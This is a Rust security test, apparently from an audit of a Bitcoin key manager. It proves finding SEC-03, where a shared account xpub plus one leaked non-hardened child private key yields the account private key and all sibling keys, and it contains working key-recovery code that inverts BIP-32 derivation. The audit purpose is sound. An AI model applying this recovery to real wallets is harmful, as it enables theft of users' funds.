//! SEC-03: the account xpub is exposed as a shareable artefact
//! (`get_account_xpub` / `get_account_xpub_string`, documented at
//! src/key_manager.rs:1081 as "Security: Only exposes account-level xpub"),
//! while `change` and `address_index` are NON-hardened (src/key_manager.rs:653-667).
//!
//! BIP-32 non-hardened derivation is invertible: given the account xpub and ONE
//! child private key, the parent extended private key - and therefore every
//! other key in the account - falls out. The crate hands out child private keys
//! through `export_secret`, `get_key_pair_for_too_insecure` and `export_keys`.
//!
//! Secure behaviour: leaking a single child private key must not compromise the
//! account's other keys.

use key_manager::bitcoin::bip32::{ChildNumber, DerivationPath};
use key_manager::bitcoin::hashes::{sha512, Hash, HashEngine, Hmac, HmacEngine};
use key_manager::bitcoin::secp256k1::{Scalar, Secp256k1, SecretKey};
use key_manager::key_type::BitcoinKeyType;

use crate::harness::{key_manager_at, Scratch};

const KEY_TYPE: BitcoinKeyType = BitcoinKeyType::P2wpkh;

#[test]
fn poc_sec_03_account_xpub_plus_one_child_key_recovers_the_account() {
    let scratch = Scratch::new("sec03");
    let km = key_manager_at(&scratch.db("victim"));
    let secp = Secp256k1::new();

    // (1) Shared with peers / monitoring, per the crate's own docs.
    let account_xpub = km.get_account_xpub(KEY_TYPE).unwrap();
    eprintln!("SEC-03: account xpub = {account_xpub}");

    // (2) ONE child private key leaks (export_secret / TOO protocol / export-keys).
    let leaked_pubkey = km.derive_keypair(KEY_TYPE, 0).unwrap();
    let leaked_priv = km.export_secret(&leaked_pubkey).unwrap();

    // (3) Attacker work: invert the two non-hardened steps
    //     account_xpub -> change(0) -> address_index(0).
    let change_path = DerivationPath::from(vec![ChildNumber::from_normal_idx(0).unwrap()]);
    let change_xpub = account_xpub.derive_pub(&secp, &change_path).unwrap();

    // child_priv = change_priv + I_L  =>  change_priv = child_priv - I_L
    let il_child = ckd_il(
        change_xpub.chain_code.as_bytes(),
        &change_xpub.public_key.serialize(),
        0,
    );
    let change_priv = sub(leaked_priv.inner, &il_child);

    // change_priv = account_priv + I_L'  =>  account_priv = change_priv - I_L'
    let il_change = ckd_il(
        account_xpub.chain_code.as_bytes(),
        &account_xpub.public_key.serialize(),
        0,
    );
    let account_priv = sub(change_priv, &il_change);

    // Sanity: the recovered account private key matches the published xpub.
    assert_eq!(
        account_priv.public_key(&secp),
        account_xpub.public_key,
        "recovered the ACCOUNT extended private key from the xpub + one child key"
    );
    eprintln!("SEC-03: recovered the account-level private key from the xpub + one child key");

    // (4) Derive the victim's *other* keys and check them against the keystore.
    let mut recovered = Vec::new();
    for index in 1u32..=4 {
        let il = ckd_il(
            change_xpub.chain_code.as_bytes(),
            &change_xpub.public_key.serialize(),
            index,
        );
        let sibling = add(change_priv, &il);

        let victim_pubkey = km.derive_keypair(KEY_TYPE, index).unwrap();
        let victim_priv = km.export_secret(&victim_pubkey).unwrap();
        let matches = sibling.secret_bytes() == victim_priv.inner.secret_bytes();
        recovered.push((index, matches));
    }
    eprintln!("SEC-03: sibling keys recovered (index, matches victim): {recovered:?}");

    let all = recovered.iter().all(|(_, ok)| *ok);
    assert!(
        !all,
        "SECURE BEHAVIOUR: leaking ONE child private key must not reveal the \
         account's other private keys; with a shared account xpub and BIP-44 \
         non-hardened change/index, all of {} sibling keys were recovered",
        recovered.len()
    );
}

/// BIP-32 CKDpriv/CKDpub left half: HMAC-SHA512(chain_code, serP(K) || ser32(i)).
fn ckd_il(chain_code: &[u8], parent_pubkey_compressed: &[u8; 33], index: u32) -> [u8; 32] {
    let mut eng = HmacEngine::<sha512::Hash>::new(chain_code);
    eng.input(parent_pubkey_compressed);
    eng.input(&index.to_be_bytes());
    let mac = Hmac::<sha512::Hash>::from_engine(eng);
    let bytes = mac.as_byte_array();
    let mut il = [0u8; 32];
    il.copy_from_slice(&bytes[..32]);
    il
}

fn add(sk: SecretKey, il: &[u8; 32]) -> SecretKey {
    sk.add_tweak(&Scalar::from_be_bytes(*il).unwrap()).unwrap()
}

fn sub(sk: SecretKey, il: &[u8; 32]) -> SecretKey {
    let neg = SecretKey::from_slice(il).unwrap().negate();
    sk.add_tweak(&Scalar::from_be_bytes(neg.secret_bytes()).unwrap())
        .unwrap()
}
